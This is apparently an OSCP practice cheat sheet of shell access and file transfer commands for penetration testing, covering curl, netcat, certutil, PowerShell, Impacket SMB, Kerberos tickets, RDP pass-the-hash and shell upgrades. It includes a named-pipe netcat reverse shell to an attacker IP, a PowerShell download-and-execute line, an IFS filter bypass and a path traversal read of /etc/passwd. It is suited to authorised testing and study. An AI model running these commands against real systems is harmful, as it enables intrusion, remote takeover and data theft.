---
title: "Shell access and file transfers"
tags: [oscp, reference]
---

# Shell access and file transfers

[Practice methodology](../../README.md#practice-exam-workflow) · [Reference index](00-Reference-Index.md)

Commands preserved from the original reference. Replace angle-bracket placeholders before running; check your installed tool’s help for version-specific options.


## curl

```bash
curl -v http://<DOMAIN>                                           # verbose output
curl -X POST http://<DOMAIN>                                      # use POST method
curl -X PUT http://<DOMAIN>                                       # use PUT method
curl --path-as-is http://<DOMAIN>/../../../../../../etc/passwd    # handle /../ or /./ in URL
curl --proxy http://127.0.0.1:8080                                # use proxy
curl -F myFile=@<FILE> http://<RHOST>                             # file upload
curl${IFS}<LHOST>/<FILE>                                          # IFS bypass
```

## File Transfer

### Certutil (Windows)
```bash
certutil -urlcache -split -f "http://<LHOST>/<FILE>" <FILE>    # download file with Windows certutil
```

### Netcat
```bash
nc -lnvp <LPORT> > <FILE>                                                                    # Listener
nc -lnvp <LPORT> -e /bin/bash                                                                # Listener with shell
nc <RHOST> <RPORT> < <FILE>                                                                  # Sender
mkfifo /tmp/backpipe;cat /tmp/backpipe|bash -i 2>&1|nc <ATTACKER_IP> 1337 > /tmp/backpipe    # named-pipe reverse shell
```

For a one-way file copy, start the receiver first and redirect its output to a file. Example: receiver runs `nc -nlvp 8080 > capture.pcap`; sender runs `nc -nv <RECEIVER_IP> 8080 < capture.pcap`. Netcat sends plaintext, so use an encrypted transfer such as SFTP/SCP or HTTPS when confidentiality matters. `curl -T <FILE> https://<HOST>/<PATH>` sends an HTTP PUT when the server accepts it; verify TLS and that the endpoint is authorized to receive the file.

To pull a file from a Windows victim, the victim can listen with its file connected to standard input, while the tester connects and saves the stream:

```cmd
C:\Tools\nc.exe -nvlp <PORT> < C:\Path\to\capture.pcap
```

```bash
nc -nv <VICTIM_IP> <PORT> > capture.pcap
```

### Impacket SMB
```bash
sudo impacket-smbserver <SHARE> ./                # serve current directory over SMB
sudo impacket-smbserver <SHARE> . -smb2support    # serve SMB share with SMB2 support
copy * \\<LHOST>\<SHARE>                          # copy Windows files to attacker SMB share
```

### PowerShell
```powershell
iwr <LHOST>/<FILE> -o <FILE>                                                                          # download file with Invoke-WebRequest alias
IEX(IWR http://<LHOST>/<FILE>) -UseBasicParsing                                                       # download and execute remote PowerShell
powershell -command Invoke-WebRequest -Uri http://<LHOST>:<LPORT>/<FILE> -Outfile C:\\temp\\<FILE>    # download file to Windows temp
```

### Python/PHP Web Servers
```bash
sudo python3 -m http.server 80    # host files over HTTP on port 80
python3 -m http.server 8000       # host files over HTTP on port 8000
sudo php -S 127.0.0.1:80          # start local PHP development web server
```

### Archive Packaging
```bash
zip <ARCHIVE>.zip <FILE>               # package one file into ZIP archive
zip -r <ARCHIVE>.zip <DIRECTORY>/      # package directory recursively into ZIP archive
unzip -l <ARCHIVE>.zip                 # list ZIP archive contents
unzip <ARCHIVE>.zip -d <OUTPUT_DIR>    # extract ZIP archive to directory
```

## FTP

```bash
ftp <RHOST>                                  # connect to FTP service
ftp -A <RHOST>                               # connect to FTP anonymously
wget -r ftp://anonymous:anonymous@<RHOST>    # recursively mirror anonymous FTP
```

## Kerberos

```bash
sudo apt-get install krb5-kdc    # install Kerberos KDC package
```

### Ticket Handling
```bash
impacket-getTGT <DOMAIN>/<USERNAME>:'<PASSWORD>'    # request TGT with password
klist                                               # list cached Kerberos tickets
kinit <USERNAME>@<REALM>                            # request Kerberos ticket interactively
export KRB5CCNAME=<FILE>.ccache                     # point tools at a ccache file
export KRB5CCNAME="$(realpath <FILE>.ccache)"      # point tools at absolute ccache path
```

Windows tools commonly use `.kirbi`; Linux Impacket/MIT Kerberos tools commonly use `.ccache`. Convert between formats with Impacket's `impacket-ticketConverter`, then load the ticket into the appropriate cache/session (`KRB5CCNAME` on Linux or a ticket-injection tool on Windows). Confirm the active ticket with `klist` and protect ticket files like credentials.

### Config: /etc/krb5.conf
```ini
[libdefaults]
  default_realm = REALM.TLD
  dns_lookup_kdc = true
  dns_lookup_realm = true

  [realms]
    REALM.TLD = {
        kdc = <fqdn>
    }

[domain_realm]
    .<domain.tld> = REALM.TLD
    <domain.tld> = REALM.TLD
```

### Ticket Conversion

```bash
# kirbi to ccache
base64 -d <USERNAME>.kirbi.b64 > <USERNAME>.kirbi              # decode base64 kirbi ticket
impacket-ticketConverter <USERNAME>.kirbi <USERNAME>.ccache    # convert kirbi to ccache
export KRB5CCNAME="$(realpath <USERNAME>.ccache)"              # use converted ccache for Kerberos tools

# ccache to kirbi
impacket-ticketConverter <USERNAME>.ccache <USERNAME>.kirbi    # convert ccache to kirbi
base64 -w0 <USERNAME>.kirbi > <USERNAME>.kirbi.base64          # encode kirbi for transfer
```

## RDP

```bash
xfreerdp /v:<RHOST> /u:<USERNAME> /p:<PASSWORD> /cert-ignore                                  # RDP login with local credentials
xfreerdp /v:<RHOST> /u:<USERNAME> /p:<PASSWORD> /d:<DOMAIN> /cert-ignore                      # RDP login with domain credentials
xfreerdp /v:<RHOST> /u:<USERNAME> /p:<PASSWORD> /dynamic-resolution +clipboard                # RDP with resizing and clipboard
xfreerdp /v:<RHOST> /u:<USERNAME> /d:<DOMAIN> /pth:'<HASH>' /dynamic-resolution +clipboard    # RDP pass-the-hash
xfreerdp /v:<RHOST> /dynamic-resolution +clipboard /tls-seclevel:0 -sec-nla                   # RDP with relaxed TLS/NLA settings
```

## SMB

```bash
smbclient -L \\<RHOST>\ -N                                        # list SMB shares anonymously
smbclient //<RHOST>/<SHARE>                                       # connect to SMB share
smbclient //<RHOST>/<SHARE> -U guest%                             # connect as guest with blank password
smbclient -m SMB3 -U '<USERNAME>%<PASSWORD>' //<RHOST>/<SHARE>    # connect to SMB share using SMB3
smbclient //<RHOST>/<SHARE> -U <USERNAME>                         # connect and prompt for password
smbclient //<RHOST>/SYSVOL -U <USERNAME>%<PASSWORD>               # access domain SYSVOL share
mount.cifs //<RHOST>/<SHARE> /mnt/remote                          # mount SMB share locally

# Download multiple files
mask""        # match all SMB files
recurse ON    # enable recursive SMB downloads
prompt OFF    # disable per-file download prompts
mget *        # download matching SMB files
```

## SSH

```bash
ssh user@<RHOST> -oKexAlgorithms=+diffie-hellman-group1-sha1    # connect to legacy SSH key exchange
scp <FILE> <USERNAME>@<RHOST>:<REMOTE_PATH>                     # copy a file over SSH
sftp <USERNAME>@<RHOST>                                         # open an encrypted file-transfer session
```

SFTP and SCP protect transfer contents in transit through SSH. For HTTPS PUT, use `curl -T <FILE> https://<HOST>/<PATH>` only when the authorized server endpoint accepts uploads; verify the TLS certificate rather than disabling certificate checks.

## Upgrading Shells

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'    # spawn interactive bash PTY
# Suspend the shell with Ctrl-Z, then run this on the local terminal:
stty raw -echo; fg
# Press Enter; in the remote PTY, set its terminal type and size:
reset
export SHELL=/bin/bash TERM=xterm-256color
stty rows 40 columns 120
# If the local terminal is left in raw mode after disconnecting: stty sane; reset

# Alternative
stty raw -echo; fg; reset; export SHELL=/bin/bash; export TERM=xterm-256color; stty rows 40 columns 120    # finish PTY setup after resuming

# Script method
script -q /dev/null -c bash    # spawn shell through script PTY
```

## Tmux

```bash
tmux new -s <SESSION>    # create a named terminal session
# Ctrl-b then d: detach and leave the session running
tmux attach -t <SESSION> # reattach later

screen -S <SESSION>      # screen alternative
# Ctrl-a then d: detach
screen -r <SESSION>      # reattach

ctrl b + w    # show windows
ctrl + "            # split horizontal
ctrl + %      # split vertical
ctrl + ,      # rename window
ctrl b + [    # enter copy mode
ctrl + /      # search in copy mode (vi)
shift + P     # start/stop logging
```

## Time Sync (Important for Kerberos)

```bash
sudo ntpdate <RHOST>                                               # sync time with target NTP
sudo ntpdate -b -u <RHOST>                                         # force immediate NTP sync
while [ 1 ]; do sudo ntpdate <RHOST>;done                          # continuous sync
sudo net time -S <IP>                                              # query SMB time
sudo timedatectl set-ntp false && sudo net time set -S <NTP_IP>    # disable NTP and set time from SMB
```

## pwncat

```bash
pwncat-cs -lp <LPORT>                                               # start pwncat listener
(local) pwncat$ download /PATH/TO/FILE/<FILE> .                     # download file from target
(local) pwncat$ upload /PATH/TO/FILE/<FILE> /PATH/TO/FILE/<FILE>    # upload file to target
# ctrl+d = back to pwncat shell
```
